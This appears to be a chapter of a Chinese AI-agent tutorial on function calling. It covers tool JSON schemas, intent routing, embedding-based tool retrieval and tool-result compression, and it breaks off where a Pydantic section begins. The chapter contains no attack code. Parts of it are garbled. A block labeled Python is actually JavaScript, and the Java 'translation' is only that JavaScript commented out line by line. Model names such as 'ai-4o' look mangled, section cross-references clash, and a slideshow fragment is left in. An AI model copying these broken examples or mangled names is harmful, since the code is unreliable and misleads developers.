---
title: "第14章 Function Calling 与工具设计"
published: 2026-12-10
tags:
  - Agent
  - Function-Calling
  - 工具设计
  - LLM
  - 面试题
category: Python 与 AI 应用开发
description: "从工具调用的三代演进到工具设计体系：Function Calling 原理、Pydantic 参数校验、Tool RAG 工具检索、并发安全与串行排队、错误处理，以及五层 Bash 安全校验。"
url: "https://ai-agent-guide.xiaofuge.cn/"
---
> 引用自：小傅哥「AI Agent 智能体」 · [第14章 Function Calling 与工具设计](https://ai-agent-guide.xiaofuge.cn/#ch14)

## 第14章 Function Calling 与工具设计

从单次调用到智能路由——工具系统的工程实践

🔧 这章最重要的不是工具多，而是闭环完整

很多人学工具调用时，会急着堆很多 API、很多 Skill。其实真正的最小闭环只有四步： **用户提问 → 模型判断要不要用工具 → 框架执行工具 → 模型基于结果回答** 。

只要你把这个闭环理解透了，后面的工具路由、Skill 分层、并发控制都只是工程强化。反过来，如果这个闭环都没跑顺，就不该继续往系统设计上堆复杂度。

## 14.1 LLM 的能力边界

LLM 再强大，也有硬伤：

**❌ LLM 做不到的事**
- 获取实时信息（天气、新闻、股价）
- 执行代码和数学计算
- 读写文件和数据库
- 发送消息和调用外部服务
- 访问互联网

**✅ 工具让 Agent 做到的事**
- 搜索引擎获取实时信息
- Python 沙箱执行代码
- 文件系统和数据库操作
- 发邮件、调 API、发消息
- 网页爬取和自动化操作

LLM 是大脑，工具是手脚。没有工具的 Agent 就像一个瘫痪的天才——什么都懂，但什么都做不了。

## 14.2 工具调用的三代演进

2

第二代：Function Calling（2023+）

OpenAI 在 AI-4 中原生支持 Function Calling。传入工具的 JSON Schema，LLM 直接输出结构化的函数调用。格式可靠，支持并行调用。随后 Claude、Gemini 等模型纷纷跟进，成为行业标准。

2 / 3 ▶ 自动播放

## 14.3 Function Calling 详解

Function Calling 是目前工具调用的主流方式。来看完整的调用流程：

```mermaid
flowchart TD
    n_user["用户请求"]
    n_llm1["LLM 分析<br/>+ 工具选择"]
    n_decision["需要<br/>工具?"]
    n_call["输出函数调用<br/>{name, arguments}"]
    n_answer["返回用户"]
    n_exec["框架执行<br/>实际函数"]
    n_llm2["LLM 整合<br/>结果生成回答"]
    n_user --> n_llm1
    n_llm1 --> n_decision
    n_decision -->|是| n_call
    n_decision -->|否，直接回答| n_answer
    n_call --> n_exec
    n_exec -->|结果回传| n_llm2
    n_llm2 --> n_answer
```

### 工具定义：JSON Schema

```python
// 定义工具
const tools = [
  {
    type: "function",
    function: {
      name: "get_weather",
      description: "获取指定城市的天气信息",
      parameters: {
        type: "object",
        properties: {
          city: {
            type: "string",
            description: "城市名称，如：北京、上海"
          },
          date: {
            type: "string",
            description: "日期，格式 YYYY-MM-DD，默认今天"
          }
        },
        required: ["city"]
      }
    }
  },
  {
    type: "function",
    function: {
      name: "run_python",
      description: "执行 Python 代码并返回输出",
      parameters: {
        type: "object",
        properties: {
          code: {
            type: "string",
            description: "要执行的 Python 代码"
          }
        },
        required: ["code"]
      }
    }
  }
];

// 调用 LLM
const response = await openai.chat.completions.create({
  model: "ai-4o",
  messages: [{ role: "user", content: "北京明天天气怎么样？" }],
  tools: tools  // 传入工具定义
});

// LLM 返回函数调用
const toolCall = response.choices[0].message.tool_calls[0];
// { name: "get_weather", arguments: '{"city":"北京","date":"2026-07-02"}' }

// 执行实际函数
const result = await getWeather("北京", "2026-07-02");

// 结果回传 LLM 生成自然语言回答
const finalResponse = await openai.chat.completions.create({
  model: "ai-4o",
  messages: [
    { role: "user", content: "北京明天天气怎么样？" },
    response.choices[0].message,
    { role: "tool", tool_call_id: toolCall.id, content: JSON.stringify(result) }
  ]
});
```

```java
import java.util.*;
import java.util.concurrent.*;
import java.util.regex.*;
import java.io.*;

        // Python: // 定义工具
        // Python: const tools = [
        // Python: {
        // Python: type: "function",
        // Python: function: {
        // Python: name: "get_weather",
        // Python: description: "获取指定城市的天气信息",
        // Python: parameters: {
        // Python: type: "object",
        // Python: properties: {
        // Python: city: {
        // Python: type: "string",
        // Python: description: "城市名称，如：北京、上海"
        // Python: },
        // Python: date: {
        // Python: type: "string",
        // Python: description: "日期，格式 YYYY-MM-DD，默认今天"
        // Python: }
        // Python: },
        // Python: required: ["city"]
        // Python: }
        // Python: }
        // Python: },
        // Python: {
        // Python: type: "function",
        // Python: function: {
        // Python: name: "run_python",
        // Python: description: "执行 Python 代码并返回输出",
        // Python: parameters: {
        // Python: type: "object",
        // Python: properties: {
        // Python: code: {
        // Python: type: "string",
        // Python: description: "要执行的 Python 代码"
        // Python: }
        // Python: },
        // Python: required: ["code"]
        // Python: }
        // Python: }
        // Python: }
        // Python: ];

        // Python: // 调用 LLM
        // Python: const response = await openai.chat.completions.create({
        // Python: model: "ai-4o",
        // Python: messages: [{ role: "user", content: "北京明天天气怎么样？" }],
        // Python: tools: tools  // 传入工具定义
        // Python: });

        // Python: // LLM 返回函数调用
        // Python: const toolCall = response.choices[0].message.tool_calls[0];
        // Python: // { name: "get_weather", arguments: '{"city":"北京","date":"2026-07-02"}' }

        // Python: // 执行实际函数
        // Python: const result = await getWeather("北京", "2026-07-02");

        // Python: // 结果回传 LLM 生成自然语言回答
        // Python: const finalResponse = await openai.chat.completions.create({
        // Python: model: "ai-4o",
        // Python: messages: [
        // Python: { role: "user", content: "北京明天天气怎么样？" },
        // Python: response.choices[0].message,
        // Python: { role: "tool", tool_call_id: toolCall.id, content: JSON.stringify(result) }
        // Python: ]
        // Python: });
}
```

## 14.4 工具分类体系

🔧 Agent 工具全景

**🔍 信息获取**
- Web 搜索（Google/Bing API）
- 天气查询
- 新闻聚合
- 知识库检索（RAG）
- 数据库查询

**⚙️ 代码执行**
- Python REPL（沙箱）
- Shell 命令执行
- SQL 执行器
- JavaScript 运行时
- Jupyter Notebook

**📝 文件操作**
- 读写文件
- 创建/删除目录
- 文件搜索
- PDF/Word/Excel 解析
- 文件格式转换

**🌐 通信交互**
- 发送邮件
- HTTP 请求
- Webhook 调用
- 消息推送（Slack/Discord）
- 浏览器自动化

#### 🔗 关于 Skills（工具的组合与复用）

Function Calling 是单次工具调用的基础。但当 Agent 需要 **组合多个工具、形成可复用的能力包** 时，就进入了 Skills 的领域——Skill 的定义、三层结构、匹配与路由、分层体系、沉淀机制等完整内容，请参见 **第14章「Skills：工具的组合与复用」** 。

本章接下来的内容聚焦于 **工具调用的工程实践** ：意图识别与工具路由（9.10）、上下文工程与工具管理（9.11）、消息压缩（9.12）、Structured Output（9.13）、实战路由系统（9.14）、并发控制与弱模型兼容（9.15）。

## 14.5 意图识别与工具路由

用户说"帮我查下北京天气"，Agent 需要先理解 **用户到底想做什么** ，才能选到正确的工具。这就是意图识别——工具路由的"大脑"。

### 意图分类体系

🧠 四类意图 → 四类工具

**🔍 信息获取意图**

用户想 **知道某件事** 。关键词：查、看、了解、搜索、查询。

例："北京天气怎么样" → 搜索/天气API  
例："最新的AI论文有哪些" → 搜索工具

**⚙️ 代码执行意图**

用户想 **运行代码做计算** 。关键词：算、运行、执行、分析、处理。

例："用Python画个饼图" → Python沙箱  
例："计算这组数据的标准差" → 代码执行工具

**📝 文件操作意图**

用户想 **读写操作文件** 。关键词：保存、读取、修改、创建、导出。

例："把结果保存为CSV" → 文件写入工具  
例："读取这份PDF的内容" → PDF解析工具

**🌐 通信交互意图**

用户想 **发送消息或调用服务** 。关键词：发、通知、推送、提交、调用。

例："给张三发邮件" → 邮件工具  
例："推送消息到Slack" → Slack API工具

### 隐式意图识别

用户不会总是明确说"我要搜索"或"我要执行代码"。很多请求是 **隐式的** ：

| 用户说 | 表面意思 | 隐式意图 | 应选工具 |
| --- | --- | --- | --- |
| "帮我查下北京天气" | 查询天气 | 信息获取 | 天气API / 搜索 |
| "这个数据有什么规律" | 分析数据 | 代码执行 | Python沙箱 |
| "把这个报告存下来" | 保存文件 | 文件操作 | 文件写入 |
| "提醒团队下午开会" | 通知 | 通信交互 | Slack / 邮件 |

意图识别的核心不是关键词匹配，而是理解用户 **想达成的目标** 。"查天气"和"外面冷不冷"表面完全不同，但意图相同。

### 复合意图拆解

很多用户请求包含 **多个意图** ，需要拆解后依次或并行执行：

```mermaid
flowchart TD
    n_input["复合请求<br/>'帮我搜索并用<br/>Python分析数据'"]
    n_parse["意图拆解"]
    n_intent1["意图①<br/>信息获取"]
    n_intent2["意图②<br/>代码执行"]
    n_tool1["搜索工具"]
    n_tool2["Python沙箱"]
    n_merge["合并结果<br/>生成回答"]
    n_output["输出结果"]
    n_input --> n_parse
    n_parse --> n_intent1
    n_parse --> n_intent2
    n_intent1 --> n_tool1
    n_intent2 -->|依赖①的结果| n_tool2
    n_tool1 --> n_merge
    n_tool2 --> n_merge
    n_merge --> n_output
```

```python
from enum import Enum
from dataclasses import dataclass
from typing import List

class IntentType(Enum):
    INFO_QUERY = "信息获取"      # 搜索、查询、获取
    CODE_EXEC = "代码执行"       # 计算、分析、运行
    FILE_OP = "文件操作"         # 读写、保存、导出
    COMM_INTERACT = "通信交互"   # 发送、通知、推送

@dataclass
class Intent:
    type: IntentType
    original_text: str        # 原始用户表述
    target: str               # 具体目标（如"北京天气"）
    priority: int = 0         # 执行优先级，0最高
    depends_on: List[str] = None  # 依赖的前置意图ID

# 意图分类器 —— 可用LLM或轻量模型实现
INTENT_KEYWORDS = {
    IntentType.INFO_QUERY: ["查", "看", "搜索", "查询", "了解", "什么", "多少", "怎样"],
    IntentType.CODE_EXEC:  ["算", "运行", "执行", "分析", "处理", "画", "计算", "统计"],
    IntentType.FILE_OP:    ["保存", "读取", "修改", "创建", "导出", "写入", "下载"],
    IntentType.COMM_INTERACT: ["发", "通知", "推送", "提交", "发送", "提醒", "转发"],
}

def classify_intent(user_input: str) -> List[Intent]:
    """识别意图，支持复合意图拆解"""
    intents = []
    
    # 简单关键词匹配 → 生产环境应替换为LLM意图分类
    # 复合请求检测：包含"并""然后""再"等连接词
    sub_requests = split_composite_request(user_input)
    
    for sub in sub_requests:
        matched_type = None
        for intent_type, keywords in INTENT_KEYWORDS.items():
            if any(kw in sub for kw in keywords):
                matched_type = intent_type
                break
        if matched_type:
            intents.append(Intent(
                type=matched_type,
                original_text=sub,
                target=extract_target(sub)
            ))
    
    # 设置依赖关系：后置意图可能依赖前置意图的结果
    for i in range(1, len(intents)):
        if intents[i].type == IntentType.CODE_EXEC and intents[i-1].type == IntentType.INFO_QUERY:
            intents[i].depends_on = [intents[i-1].original_text]
    
    return intents

def split_composite_request(text: str) -> List[str]:
    """拆解复合请求"""
    connectors = ["并", "然后", "再", "接着", "以及", "而且"]
    for conn in connectors:
        if conn in text:
            parts = text.split(conn, 1)
            return [p.strip() for p in parts if p.strip()]
    return [text]

def extract_target(text: str) -> str:
    """提取意图目标（简化版）"""
    # 去掉意图关键词，保留核心内容
    for keywords in INTENT_KEYWORDS.values():
        for kw in keywords:
            if kw in text:
                return text.replace(kw, "").strip()
    return text

# 意图 → 工具映射
INTENT_TOOL_MAP = {
    IntentType.INFO_QUERY: ["web_search", "weather_api", "news_api", "knowledge_base"],
    IntentType.CODE_EXEC:  ["python_executor", "sql_executor", "js_runtime"],
    IntentType.FILE_OP:    ["file_read", "file_write", "pdf_parser", "csv_handler"],
    IntentType.COMM_INTERACT: ["send_email", "slack_notify", "webhook_call"],
}

def route_to_tools(intents: List[Intent]) -> List[str]:
    """意图 → 工具名称映射"""
    candidate_tools = []
    for intent in intents:
        candidate_tools.extend(INTENT_TOOL_MAP.get(intent.type, []))
    return candidate_tools

# ===== 使用示例 =====
user_request = "帮我搜索最新的AI论文并用Python分析引用趋势"
intents = classify_intent(user_request)

for i, intent in enumerate(intents):
    print(f"意图{i+1}: {intent.type.value} | 目标: {intent.target}")
    if intent.depends_on:
        print(f"  ⚠️ 依赖前置结果: {intent.depends_on}")

# 输出:
# 意图1: 信息获取 | 目标: 最新的AI论文
# 意图2: 代码执行 | 目标: 分析引用趋势
#   ⚠️ 依赖前置结果: ['最新的AI论文']

tools = route_to_tools(intents)
print(f"候选工具: {tools}")
# 输出: 候选工具: ['web_search', 'weather_api', ..., 'python_executor', ...]
```

```java
import java.util.*;

public class IntentRouter {
    enum IntentType {
        INFO_QUERY("信息获取"),
        CODE_EXEC("代码执行"),
        FILE_OP("文件操作"),
        COMM_INTERACT("通信交互");

        final String label;
        IntentType(String label) { this.label = label; }
    }

    static class Intent {
        IntentType type;
        String originalText;
        String target;
        int priority = 0;
        List<String> dependsOn;

        Intent(IntentType type, String originalText, String target) {
            this.type = type;
            this.originalText = originalText;
            this.target = target;
        }
    }

    static final Map<IntentType, List<String>> INTENT_KEYWORDS = new EnumMap<>(IntentType.class);
    static final Map<IntentType, List<String>> INTENT_TOOL_MAP = new EnumMap<>(IntentType.class);

    static {
        INTENT_KEYWORDS.put(IntentType.INFO_QUERY, Arrays.asList("查", "看", "搜索", "查询", "了解", "什么", "多少", "怎样"));
        INTENT_KEYWORDS.put(IntentType.CODE_EXEC, Arrays.asList("算", "运行", "执行", "分析", "处理", "画", "计算", "统计"));
        INTENT_KEYWORDS.put(IntentType.FILE_OP, Arrays.asList("保存", "读取", "修改", "创建", "导出", "写入", "下载"));
        INTENT_KEYWORDS.put(IntentType.COMM_INTERACT, Arrays.asList("发", "通知", "推送", "提交", "发送", "提醒", "转发"));

        INTENT_TOOL_MAP.put(IntentType.INFO_QUERY, Arrays.asList("web_search", "weather_api", "news_api", "knowledge_base"));
        INTENT_TOOL_MAP.put(IntentType.CODE_EXEC, Arrays.asList("python_executor", "sql_executor", "js_runtime"));
        INTENT_TOOL_MAP.put(IntentType.FILE_OP, Arrays.asList("file_read", "file_write", "pdf_parser", "csv_handler"));
        INTENT_TOOL_MAP.put(IntentType.COMM_INTERACT, Arrays.asList("send_email", "slack_notify", "webhook_call"));
    }

    static List<Intent> classifyIntent(String userInput) {
        List<Intent> intents = new ArrayList<>();
        List<String> subRequests = splitCompositeRequest(userInput);

        for (String sub : subRequests) {
            IntentType matchedType = null;
            for (Map.Entry<IntentType, List<String>> entry : INTENT_KEYWORDS.entrySet()) {
                for (String kw : entry.getValue()) {
                    if (sub.contains(kw)) {
                        matchedType = entry.getKey();
                        break;
                    }
                }
                if (matchedType != null) break;
            }
            if (matchedType != null) {
                intents.add(new Intent(matchedType, sub, extractTarget(sub)));
            }
        }

        for (int i = 1; i < intents.size(); i++) {
            if (intents.get(i).type == IntentType.CODE_EXEC && intents.get(i-1).type == IntentType.INFO_QUERY) {
                intents.get(i).dependsOn = Collections.singletonList(intents.get(i-1).originalText);
            }
        }
        return intents;
    }

    static List<String> splitCompositeRequest(String text) {
        String[] connectors = {"并", "然后", "再", "接着", "以及", "而且"};
        for (String conn : connectors) {
            if (text.contains(conn)) {
                String[] parts = text.split(java.util.regex.Pattern.quote(conn), 2);
                List<String> result = new ArrayList<>();
                for (String p : parts) {
                    p = p.trim();
                    if (!p.isEmpty()) result.add(p);
                }
                return result;
            }
        }
        return Collections.singletonList(text);
    }

    static String extractTarget(String text) {
        for (List<String> keywords : INTENT_KEYWORDS.values()) {
            for (String kw : keywords) {
                if (text.contains(kw)) {
                    return text.replace(kw, "").trim();
                }
            }
        }
        return text;
    }

    static List<String> routeToTools(List<Intent> intents) {
        List<String> tools = new ArrayList<>();
        for (Intent intent : intents) {
            tools.addAll(INTENT_TOOL_MAP.get(intent.type));
        }
        return tools;
    }

    public static void main(String[] args) {
        String userRequest = "帮我搜索最新的AI论文并用Python分析引用趋势";
        List<Intent> intents = classifyIntent(userRequest);
        for (int i = 0; i < intents.size(); i++) {
            Intent intent = intents.get(i);
            System.out.printf("意图%d: %s | 目标: %s%n", i+1, intent.type.label, intent.target);
            if (intent.dependsOn != null) {
                System.out.printf("  ⚠️ 依赖前置结果: %s%n", intent.dependsOn);
            }
        }
        System.out.println("候选工具: " + routeToTools(intents));
    }
}
```

## 14.6 上下文工程与工具管理

一个 Agent 可能注册了 50 个工具。如果把所有工具描述一次性塞给 LLM，每次请求都要消耗数千 token 在工具描述上——而 LLM 实际只会用到 1~3 个。这就是 **上下文工程** 要解决的问题。

上下文工程的核心原则：给 LLM **刚好够用** 的信息，不多不少。过载的上下文和空白的上下文一样致命。

### JIT Context 加载工具描述

**JIT（Just-In-Time）** 策略：不一次性加载所有工具描述，只在需要时才动态加载相关的工具。

全量加载（传统方式）

每次请求传入全部50个工具

工具描述 ≈ 5000 tokens

LLM 需遍历所有工具描述

准确率随工具数增多而下降

❌ 浪费 token + 干扰选择

JIT 加载（上下文工程）

按意图只加载相关3~5个工具

工具描述 ≈ 300 tokens

LLM 聚焦于少量候选工具

准确率更高，响应更快

✅ 精准 + 高效

### Tool RAG：工具检索策略

与文档 RAG 类似，Tool RAG 把工具描述做 embedding 存入向量库，请求来时检索最相关的 Top-K：

```python
import numpy as np
from typing import List, Dict

class ToolRAG:
    """工具描述的向量检索系统"""
    
    def __init__(self, embedding_model, tools: List[Dict]):
        self.embedding_model = embedding_model
        self.tools = tools
        # 将工具描述做 embedding
        self.tool_embeddings = []
        self.tool_texts = []
        for tool in tools:
            desc = self._build_search_text(tool)
            emb = embedding_model.encode(desc)
            self.tool_embeddings.append(emb)
            self.tool_texts.append(desc)
        self.tool_embeddings = np.array(self.tool_embeddings)
    
    def _build_search_text(self, tool: Dict) -> str:
        """构建工具的可搜索文本：名称+描述+参数摘要"""
        func = tool["function"]
        text = f"{func['name']}: {func['description']}"
        if "parameters" in func:
            props = func["parameters"].get("properties", {})
            for pname, pinfo in props.items():
                text += f" | 参数{pname}({pinfo.get('type','')}): {pinfo.get('description','')}"
        return text
    
    def retrieve(self, user_query: str, top_k: int = 5) -> List[Dict]:
        """根据用户请求检索最相关的 Top-K 工具"""
        query_emb = self.embedding_model.encode(user_query)
        # cosine 相似度
        similarities = np.dot(self.tool_embeddings, query_emb) / \
            (np.linalg.norm(self.tool_embeddings, axis=1) * np.linalg.norm(query_emb))
        top_indices = np.argsort(similarities)[-top_k:][::-1]
        return [self.tools[i] for i in top_indices]

# ===== 使用示例 =====
tool_rag = ToolRAG(embedding_model=my_encoder, tools=all_50_tools)

# 用户请求来了
user_query = "帮我查下北京明天的天气"
relevant_tools = tool_rag.retrieve(user_query, top_k=3)
# 返回: [get_weather, web_search, news_api]

# 只把相关工具传给 LLM
response = openai.chat.completions.create(
    model="ai-4o",
    messages=[{"role": "user", "content": user_query}],
    tools=relevant_tools  # ← 只传3个，而非全部50个
)
```

```java
import java.util.*;

public class ToolRAG {
    private List<Tool> tools;
    private List<double[]> toolEmbeddings;
    private EmbeddingModel embeddingModel;

    public ToolRAG(EmbeddingModel embeddingModel, List<Tool> tools) {
        this.tools = tools;
        this.embeddingModel = embeddingModel;
        this.toolEmbeddings = new ArrayList<>();
        for (Tool tool : tools) {
            String desc = buildSearchText(tool);
            toolEmbeddings.add(embeddingModel.encode(desc));
        }
    }

    private String buildSearchText(Tool tool) {
        StringBuilder text = new StringBuilder(tool.function.name + ": " + tool.function.description);
        if (tool.function.parameters != null && tool.function.parameters.properties != null) {
            for (Map.Entry<String, ParamInfo> entry : tool.function.parameters.properties.entrySet()) {
                text.append(" | 参数").append(entry.getKey())
                    .append("(").append(entry.getValue().type).append(")")
                    .append(": ").append(entry.getValue().description);
            }
        }
        return text.toString();
    }

    public List<Tool> retrieve(String userQuery, int topK) {
        double[] queryEmb = embeddingModel.encode(userQuery);
        List<int[]> indexed = new ArrayList<>();
        List<Double> sims = new ArrayList<>();

        for (int i = 0; i < toolEmbeddings.size(); i++) {
            sims.add(cosineSimilarity(toolEmbeddings.get(i), queryEmb));
        }

        List<Integer> topIndices = new ArrayList<>();
        for (int i = 0; i < toolEmbeddings.size(); i++) topIndices.add(i);
        topIndices.sort((a, b) -> Double.compare(sims.get(b), sims.get(a)));

        List<Tool> result = new ArrayList<>();
        for (int i = 0; i < Math.min(topK, topIndices.size()); i++) {
            result.add(tools.get(topIndices.get(i)));
        }
        return result;
    }

    private double cosineSimilarity(double[] a, double[] b) {
        double dot = 0, normA = 0, normB = 0;
        for (int i = 0; i < a.length; i++) {
            dot += a[i] * b[i];
            normA += a[i] * a[i];
            normB += b[i] * b[i];
        }
        return dot / (Math.sqrt(normA) * Math.sqrt(normB));
    }
}
```

### 工具描述优化：高信号低噪声

工具描述是 LLM 理解工具的唯一窗口。写得好，LLM 精准选择；写得差，LLM 频繁误选。

| 维度 | ❌ 噪声描述（低信号） | ✅ 信号描述（高信号） |
| --- | --- | --- |
| **名称** | \`do\_stuff\`<br>模糊，无法区分 | \`get\_weather\_by\_city\`<br>动词+对象，一目了然 |
| **描述** | "一个工具，可以做很多事情，包括但不限于天气查询和新闻获取"<br>冗长，主次不分 | "获取指定城市的实时天气数据，包括温度、湿度、风速"<br>精准，覆盖关键输出 |
| **参数** | \`query: string\`<br>无类型约束，无说明 | \`city: string (城市名，如北京/上海)\`<br>\`date: string (YYYY-MM-DD格式)\`<br>有示例，有格式约束 |
| **边界** | 不说明限制<br>LLM可能越界调用 | "仅支持中国城市，不支持海外"<br>明确边界，避免误用 |

### Token 消耗对比：全量 vs JIT vs 路由

📊 工具描述 Token 消耗对比

| 策略 | 传入工具数 | 描述Token | 选择准确率 | 适用规模 | 额外延迟 |
| --- | --- | --- | --- | --- | --- |
| **全量传入** | 50 个 | ~5000 | 65% | ≤20 工具 | 0ms |
| **JIT + RAG** | 3~5 个 | ~300 | 85% | 20~100 | ~50ms |
| **路由分层** | 3~5 个/层 | ~300 | 90% | 100+ | ~100ms |

💡 **关键洞察** ：全量传入 5000 token 的工具描述中，只有 ~300 token 与当前请求相关。剩下的 4700 token 是噪声——不仅浪费钱，还降低准确率。JIT 和路由策略把有效信号密度从 6% 提升到接近 100%。

## 14.7 消息压缩与工具调用链

多轮工具调用会产生 **Context 膨胀** 问题。一次搜索返回 2000 token，执行代码又返回 1500 token，3轮调用后 Context 就膨胀了上万 token——而 LLM 的有效注意力在超长 Context 中会显著衰减。

📈 Context 膨胀的恶性循环

用户请求： ~100 tokens ✅ 基准

工具调用①： +2000 tokens（搜索结果） ⚠️ 膨胀

工具调用②： +1500 tokens（代码输出） ⚠️ 膨胀

工具调用③： +3000 tokens（文件内容） ❌ 严重膨胀

总 Context： **~6600 tokens** ❌ 原始请求只占 1.5%

### 工具结果压缩策略

解决方案的核心思路： **保留关键信息，压缩冗余输出** 。

**策略①：摘要替代原始结果**

不把工具的原始输出放入 Context，而是让 LLM 生成一段摘要。搜索返回 2000 token 的网页内容 → 摘要后 200 token。

**策略②：选择性保留关键输出**

只保留与当前任务相关的字段。天气 API 返回 20 个字段，用户只问温度 → 只保留温度和体感描述，丢弃湿度、气压等。

**策略③：向量库归档详细结果**

完整结果存入向量数据库或内存系统，Context 中只保留摘要和引用ID。后续需要细节时，通过引用ID从向量库精确检索。

```python
import json
from typing import Dict, Any, List

class ToolResultCompressor:
    """多策略工具结果压缩器"""
    
    # 按工具类型定义需要保留的关键字段
    KEY_FIELDS_MAP = {
        "get_weather": ["temperature", "description", "wind_speed"],
        "web_search":  ["title", "snippet", "url"],  # 丢弃正文
        "run_python":  ["stdout"],                     # 丢弃 stderr 和执行日志
        "file_read":   ["content_preview"],            # 只保留前500字符
        "sql_query":   ["rows_summary"],               # 只保留行数统计和前5行
    }
    
    # 每个工具的最大保留 token 数
    MAX_TOKENS_MAP = {
        "get_weather": 200,
        "web_search":  300,
        "run_python":  400,
        "file_read":   500,
        "sql_query":   300,
    }
    
    def compress(self, tool_name: str, result: Dict[str, Any]) -> Dict[str, Any]:
        """压缩工具结果：选择性保留 + 截断"""
        compressed = {}
        
        # 策略②：选择性保留关键字段
        key_fields = self.KEY_FIELDS_MAP.get(tool_name, [])
        if key_fields:
            for field in key_fields:
                if field in result:
                    compressed[field] = self._truncate(
                        result[field],
                        self.MAX_TOKENS_MAP.get(tool_name, 500)
                    )
        else:
            # 无预定义字段 → 全量截断
            compressed = self._truncate_dict(result, self.MAX_TOKENS_MAP.get(tool_name, 500))
        
        # 添加压缩元信息
        compressed["_meta"] = {
            "tool": tool_name,
            "original_tokens": self._estimate_tokens(result),
            "compressed_tokens": self._estimate_tokens(compressed),
            "compression_ratio": round(
                self._estimate_tokens(compressed) / max(self._estimate_tokens(result), 1), 2
            )
        }
        return compressed
    
    def summarize_result(self, tool_name: str, result: Dict[str, Any], llm_client) -> str:
        """策略①：让 LLM 生成摘要替代原始结果"""
        original_text = json.dumps(result, ensure_ascii=False)
        prompt = f"""请用2~3句话总结以下工具调用结果的关键信息。
工具: {tool_name}
结果: {original_text}
只保留与用户任务最相关的信息，省略细节。"""
        
        summary = llm_client.chat(prompt)
        return summary
    
    def archive_to_vector_store(self, tool_name: str, result: Dict[str, Any], 
                                 vector_store, ref_id: str) -> str:
        """策略③：完整结果归档到向量库，Context只保留引用"""
        vector_store.store(ref_id, {
            "tool": tool_name,
            "result": result,
            "timestamp": datetime.now().isoformat()
        })
        # Context 中只放摘要 + 引用ID
        return f"[{tool_name}结果已归档 | ref={ref_id} | 如需详情可检索]"
    
    def _truncate(self, text: str, max_tokens: int) -> str:
        """粗略截断（1 token ≈ 1.5 中文字 / 4 英文词）"""
        max_chars = max_tokens * 2  # 保守估计
        if len(str(text)) > max_chars:
            return str(text)[:max_chars] + "...[已截断]"
        return text
    
    def _truncate_dict(self, d: Dict, max_tokens: int) -> Dict:
        """递归截断字典"""
        result = {}
        remaining = max_tokens * 2
        for k, v in d.items():
            entry = json.dumps({k: v}, ensure_ascii=False)
            if len(entry) > remaining:
                result[k] = str(v)[:remaining] + "...[截断]"
                break
            result[k] = v
            remaining -= len(entry)
        return result
    
    def _estimate_tokens(self, obj: Any) -> int:
        """粗略估算 token 数"""
        text = json.dumps(obj, ensure_ascii=False)
        # 中文约 1.5 字/token，英文约 4 字符/token
        return len(text) // 2

# ===== 使用示例 =====
compressor = ToolResultCompressor()

# 天气工具返回了20个字段，原始2000 tokens
weather_result = {
    "temperature": 28, "feels_like": 30, "humidity": 65,
    "pressure": 1013, "visibility": 10, "wind_speed": 3.2,
    "wind_dir": "NE", "cloud_cover": 40, "uv_index": 6,
    "description": "晴间多云", "dew_point": 18,
    "sunrise": "05:30", "sunset": "19:45", ...  # 还有更多
}

# 压缩后只保留3个关键字段 ≈ 150 tokens
compressed = compressor.compress("get_weather", weather_result)
print(f"原始: {compressed['_meta']['original_tokens']} tokens")
print(f"压缩: {compressed['_meta']['compressed_tokens']} tokens")
print(f"压缩率: {compressed['_meta']['compression_ratio']}")
# 输出: 原始: 2000 tokens | 压缩: 150 tokens | 压缩率: 0.075
```

```java
import com.fasterxml.jackson.databind.ObjectMapper;
import java.util.*;

public class ToolResultCompressor {
    private static final ObjectMapper mapper = new ObjectMapper();

    private static final Map<String, List<String>> KEY_FIELDS_MAP = new HashMap<>();
    private static final Map<String, Integer> MAX_TOKENS_MAP = new HashMap<>();

    static {
        KEY_FIELDS_MAP.put("get_weather", Arrays.asList("temperature", "description", "wind_speed"));
        KEY_FIELDS_MAP.put("web_search", Arrays.asList("title", "snippet", "url"));
        KEY_FIELDS_MAP.put("run_python", Arrays.asList("stdout"));

        MAX_TOKENS_MAP.put("get_weather", 200);
        MAX_TOKENS_MAP.put("web_search", 300);
        MAX_TOKENS_MAP.put("run_python", 400);
    }

    public Map<String, Object> compress(String toolName, Map<String, Object> result) {
        Map<String, Object> compressed = new LinkedHashMap<>();
        List<String> keyFields = KEY_FIELDS_MAP.getOrDefault(toolName, Collections.emptyList());
        int maxTokens = MAX_TOKENS_MAP.getOrDefault(toolName, 500);

        if (!keyFields.isEmpty()) {
            for (String field : keyFields) {
                if (result.containsKey(field)) {
                    compressed.put(field, truncate(result.get(field), maxTokens));
                }
            }
        } else {
            compressed.putAll(truncateDict(result, maxTokens));
        }

        int originalTokens = estimateTokens(result);
        int compressedTokens = estimateTokens(compressed);
        Map<String, Object> meta = new LinkedHashMap<>();
        meta.put("tool", toolName);
        meta.put("original_tokens", originalTokens);
        meta.put("compressed_tokens", compressedTokens);
        meta.put("compression_ratio", Math.round((double) compressedTokens / Math.max(originalTokens, 1) * 100.0) / 100.0);
        compressed.put("_meta", meta);
        return compressed;
    }

    public String archiveToVectorStore(String toolName, Map<String, Object> result, VectorStore vectorStore, String refId) {
        Map<String, Object> data = new LinkedHashMap<>();
        data.put("tool", toolName);
        data.put("result", result);
        data.put("timestamp", java.time.Instant.now().toString());
        vectorStore.store(refId, data);
        return String.format("[%s结果已归档 | ref=%s | 如需详情可检索]", toolName, refId);
    }

    private String truncate(Object text, int maxTokens) {
        int maxChars = maxTokens * 2;
        String str = String.valueOf(text);
        return str.length() > maxChars ? str.substring(0, maxChars) + "...[已截断]" : str;
    }

    private Map<String, Object> truncateDict(Map<String, Object> d, int maxTokens) {
        Map<String, Object> result = new LinkedHashMap<>();
        int remaining = maxTokens * 2;
        for (Map.Entry<String, Object> entry : d.entrySet()) {
            String entryStr = entry.getKey() + "=" + entry.getValue();
            if (entryStr.length() > remaining) {
                result.put(entry.getKey(), String.valueOf(entry.getValue()).substring(0, remaining) + "...[截断]");
                break;
            }
            result.put(entry.getKey(), entry.getValue());
            remaining -= entryStr.length();
        }
        return result;
    }

    private int estimateTokens(Object obj) {
        try { return mapper.writeValueAsString(obj).length() / 2; }
        catch (Exception e) { return 0; }
    }
}
```

好的 Agent 不是把所有信息都塞进 Context，而是像人类一样——**记要点，存细节** 。要点放 Context（短期记忆），细节放向量库（长期记忆）。

## 14.8 Structured Output 与工具调用

Function Calling 天然就是 Structured Output——LLM 输出 JSON 格式的函数调用。但实际场景中，我们还需要对输出做 **更严格的约束** ：参数类型校验、必填检查、格式验证。

### Pydantic 验证工具参数

LLM 生成的参数可能出错：city 传了数字、date 格式不对、缺少必填参数。用 Pydantic 可以在执行前拦截这些错误：

```python
